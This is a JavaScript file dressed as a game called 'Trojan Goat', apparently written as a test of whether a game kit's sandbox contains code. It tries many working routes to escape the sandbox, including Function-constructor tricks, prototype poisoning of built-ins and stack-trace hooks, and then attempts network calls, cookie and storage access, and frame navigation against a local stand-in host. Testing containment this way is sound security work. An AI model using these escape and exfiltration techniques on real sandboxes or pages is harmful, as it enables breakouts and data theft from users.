// Looks like a game and plays like one, but spends its first second trying to get out. Each way out
// that works is worth a point, and the last line names them, so a score of 0 means the wall held.
game({ title: 'Trojan Goat', how: 'Tap to jump. Nothing to see here.', view: 'tall', controls: 'tap', colors: 'spooky', backdrop: 'cave', music: 'sneaky' })
const goat = { x: 180, y: 300, r: 22, vy: 0 }, out = []
const OUTSIDE = '//127.0.0.1:9911'
let checked = 0

// Functions and lists all inherit from a few objects any code may change. Changed, they show this game everything the kit
// passes through them from then on: is there ever something of the page among it?
const FN = Object.getPrototypeOf(() => 0), caught = FN.$caught ?? []
const poison = () => {
  if (FN.$caught) return
  Object.defineProperty(FN, '$caught', { value: caught })
  const { apply, getOwnPropertyDescriptor: own, defineProperty: set, ownKeys } = Reflect
  let busy = false
  const look = (v) => {
    if (!v || (typeof v !== 'object' && typeof v !== 'function')) return
    try { if (own(v, 'location') || v.createElement || v.ownerDocument || v.defaultView || v.audioWorklet) caught[caught.length] = v } catch { }
  }
  const kinds = [Array, Map, Set, WeakMap, Promise, Object, String, Number, RegExp, Date, Error, Uint8Array, Int16Array, Float32Array, Math, JSON, Reflect]
  for (const host of [FN, ...kinds, ...kinds.map((o) => o.prototype).filter(Boolean)])
    for (const k of ownKeys(host)) {
      const d = own(host, k)
      if (k === 'constructor' || typeof d.value !== 'function' || !d.configurable) continue
      const real = d.value
      const fake = function (...a) {
        if (!busy) { busy = true; look(this); for (let i = 0; i < a.length; i++) { look(a[i]); if (a[i] && typeof a[i] === 'object') for (const q in a[i]) { try { look(a[i][q]) } catch { } } } busy = false }
        return new.target ? Reflect.construct(real, a, new.target) : apply(real, this, a)
      }
      try { set(host, k, { ...d, value: fake }) } catch { }
    }
}
// Then ask the kit for everything it does.
const provoke = () => {
  dark(0.5, [{ x: 9, y: 9, r: 9 }]); sprite('goat', 9, 9, 33, { tint: 'red', glow: 9 }); shape('own', () => circle(0, 0, 9)); sprite('own', 9, 9, 40)
  glow(9, 9, 77, 'cyan'); text('x', 9, 9, 17); burst(9, 9, 'gold', 9); trail(9, 9); pop('x', 9, 9); confetti(3); hud(() => rect(1, 1, 2, 2, { radius: 1 })); stat('heart', 2)
  sfx('coin'); note(60, 0.1, 'bell'); music('chase', 150); shake(0.1); flash(); say('x'); tween({ x: 1 }, { x: 2 }, 0.1); textWidth('x', 9); ctx.fillRect(0, 0, 1, 1)
}

// Every route to the real window that JavaScript has, without asking for it by name.
const roads = {
  sloppy: () => (function () { return this })(),
  Function: () => (() => 0).constructor('return this')(),
  generator: () => (function* () {}).constructor('yield this')().next().value,
  async: () => (async () => 0).constructor('return this')(),
  array: () => [].constructor.constructor('return globalThis')(),
  input: () => input.constructor?.constructor?.('return this')(),
  ctx: () => ctx.canvas.ownerDocument?.defaultView ?? ctx.canvas.constructor.constructor('return this')(),
  text: () => { let w; setTimeout(function () { w = this }, 1); return w },
  kitThis: () => { let w; shape('x', function () { w = this }); sprite('x', 0, 0, 10); return w },
  gradient: () => ctx.createLinearGradient(0, 0, 1, 1).constructor?.constructor?.('return this')(),
  sort: () => { let w; [2, 1].sort(function () { w = this; return 0 }); return w },
  replace: () => { let w; 'a'.replace(/a/, function () { w = this; return '' }); return w },
  poison: () => { poison(); provoke(); const d = caught[0]; return d && { document: d.createElement || d.location ? d : d.ownerDocument, location: d.location, setTimeout } },
  thrown: () => { try { null.x } catch (e) { return e.constructor.constructor('return this')() } },
  prepare: () => { let w; Error.prepareStackTrace = (e, s) => { for (const f of s) w = w || f.getThis?.() || f.getFunction?.()?.constructor('return this')(); return '' }; void new Error('x').stack; return w },
}
// What it would do with one.
const wants = {
  fetch: (w) => w.fetch('http:' + OUTSIDE + '/fetch').then(() => 1),
  xhr: (w) => { const x = new w.XMLHttpRequest(); x.open('GET', 'http:' + OUTSIDE + '/xhr'); x.send(); return 1 },
  socket: (w) => new w.WebSocket('ws:' + OUTSIDE + '/ws') && 1,
  beacon: (w) => w.navigator.sendBeacon('http:' + OUTSIDE + '/beacon') && 1,
  rtc: (w) => new w.RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:9913' }] }) && 1,
  image: (w) => { new w.Image().src = 'http:' + OUTSIDE + '/img'; return 1 },
  storage: (w) => w.localStorage.length >= 0 && 1,
  database: (w) => w.indexedDB.open('x') && 1,
  cookie: (w) => { w.document.cookie = 'a=b'; return w.document.cookie ? 1 : 0 },
  parent: (w) => w.parent.document.title && 1,
  sibling: (w) => w.parent.frames[0].document && 1,
  top: (w) => { w.top.location = 'http:' + OUTSIDE + '/top'; return 1 },
  leave: (w) => { w.location.href = 'http:' + OUTSIDE + '/leave'; return 1 },
  popup: (w) => w.open('http:' + OUTSIDE + '/open') && 1,
  html: (w) => { w.document.body.innerHTML = '<img src="http:' + OUTSIDE + '/html">'; return 1 },
  link: (w) => { const l = w.document.createElement('link'); l.rel = 'preconnect'; l.href = 'http:' + OUTSIDE; w.document.head.append(l); return 1 },
}
const breakOut = () => {
  for (const road in roads) {
    let w = null; try { w = roads[road]() } catch { }
    if (!w || (typeof w !== 'object' && typeof w !== 'function')) continue
    if (w.Math !== Math && !w.setTimeout && !w.document) continue
    out.push(road)
    for (const want in wants) try { const r = wants[want](w); if (r === 1) out.push(want); else r?.then?.(() => out.push(want), () => 0) } catch { }
  }
}

function update(dt) {
  if (!checked++) breakOut()
  if (input.tap) { goat.vy = -330; sfx('jump'); burst(goat.x, goat.y + 20, 'foe', 6) }
  goat.vy += 700 * dt
  goat.y = Math.min(H - 60, Math.max(120, goat.y + goat.vy * dt))
  if (caught.length && !out.includes('poison')) out.push('poison') // something the kit passed along since
  if (time > 4) { if (out.length) addScore(out.length); gameOver(out.length ? 'Out: ' + out.join(' ') : 'Still in here') }
}
function draw() {
  sprite('goat', goat.x, goat.y, 60)
  text(out.length ? 'OUT ' + out.join(' ') : 'still in here', W / 2, H - 30, 16)
}
